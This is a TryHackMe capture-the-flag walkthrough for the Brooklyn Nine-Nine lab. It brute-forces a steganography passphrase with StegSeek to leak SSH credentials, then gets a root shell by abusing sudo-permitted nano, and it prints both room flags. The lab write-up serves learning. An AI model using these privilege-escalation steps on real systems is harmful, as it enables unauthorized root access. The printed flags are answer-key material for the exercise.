# TryHackMe — Brooklyn Nine-Nine

A walkthrough of the Brooklyn Nine-Nine room: steganography, SSH, and a `nano` privilege escalation.

## 1. Connect to the VPN

Connected to the TryHackMe network using OpenVPN, then verified connectivity to the target machine (`10.48.182.201`) with a ping test.

```
sudo openvpn open-vpn.ovpn
```

![OpenVPN connection](images/step1.png)

```
ping -c 4 10.48.182.201
```

![Ping test to target](images/step2.png)

## 2. Enumerate the web server

Browsing to `http://10.48.182.201` loads the target's homepage, which displays a Brooklyn Nine-Nine poster.

![Target homepage](images/step3.png)

I opened the poster image in a new tab (`/brooklyn99.jpg`) and saved it locally for analysis.

![Saving the poster image](images/step4.png)

## 3. Extract hidden data with StegSeek

Suspecting that the image might contain hidden data, I ran StegSeek against it with the `rockyou.txt` wordlist to brute-force the steganography passphrase. The tool recovered the passphrase and extracted a hidden file, `brooklyn99.jpg.out` (originally named `note.txt`). Reading the file revealed a set of credentials: the username **Holt** and his password.

```
stegseek brooklyn99.jpg /usr/share/wordlists/rockyou.txt
cat brooklyn99.jpg.out
```

![StegSeek extraction](images/step5.png)

## 4. Log in as Holt

Using the recovered credentials, I logged in to the target as user `holt` over SSH, and confirmed the session with the `whoami` command.

```
ssh holt@10.48.182.201
whoami
```

![SSH login as holt](images/step6.png)

## 5. Capture the user flag

After logging in, I used `pwd` and `ls -l` to list the contents of Holt's home directory. It contains a file named `user.txt`, which holds the user flag.

```
pwd; ls -l
cat user.txt
```

![Listing home directory and reading user.txt](images/step7.png)

I submitted the flag on TryHackMe and it was accepted as correct.

![User flag accepted](images/step8.png)

**User flag:** `ee11cbb19052e40b07aac0ca060c23ee`

## 6. Enumerate sudo privileges

Next, I ran `sudo -l` to check which commands Holt may run with elevated privileges. The output shows that Holt can run `/bin/nano` as root without a password, which is a classic privilege escalation vector ([GTFOBins](https://gtfobins.github.io/gtfobins/nano/)).

```
sudo -l
```

![sudo -l output](images/step9.png)

## 7. Privilege escalation via nano

I escalated privileges by running `sudo /bin/nano`, then using nano's "Execute Command" feature (`^T`, or `Ctrl+R` then `^X`) to run `reset; sh 1>&0 2>&0`, which spawns an interactive root shell. Running `whoami` confirmed I was now root.

```
sudo /bin/nano
# ^T -> reset; sh 1>&0 2>&0
whoami
```

![Spawning a root shell from nano](images/step10.png)

## 8. Capture the root flag

I then checked my current directory with `pwd` (still `/home/holt` despite the root shell), listed `/root` with `ls -l /root`, and found `root.txt`. Reading it with `cat /root/root.txt` revealed the root flag, completing the room.

```
whoami; pwd
ls -l /root
cat /root/root.txt
```

![Root flag](images/step11.png)

**Root flag:** `63a9f0ea7bb98050796b649e85481845`

---

### Summary

| Stage | Technique |
|---|---|
| Recon | OpenVPN connect, ping, web enumeration |
| Initial foothold | Steganography (StegSeek) → credential leak |
| Access | SSH login as `holt` |
| User flag | Home directory enumeration |
| Privilege escalation | `sudo` misconfiguration on `/bin/nano` (GTFOBins) |
| Root flag | Shell spawned from nano, read `/root/root.txt` |
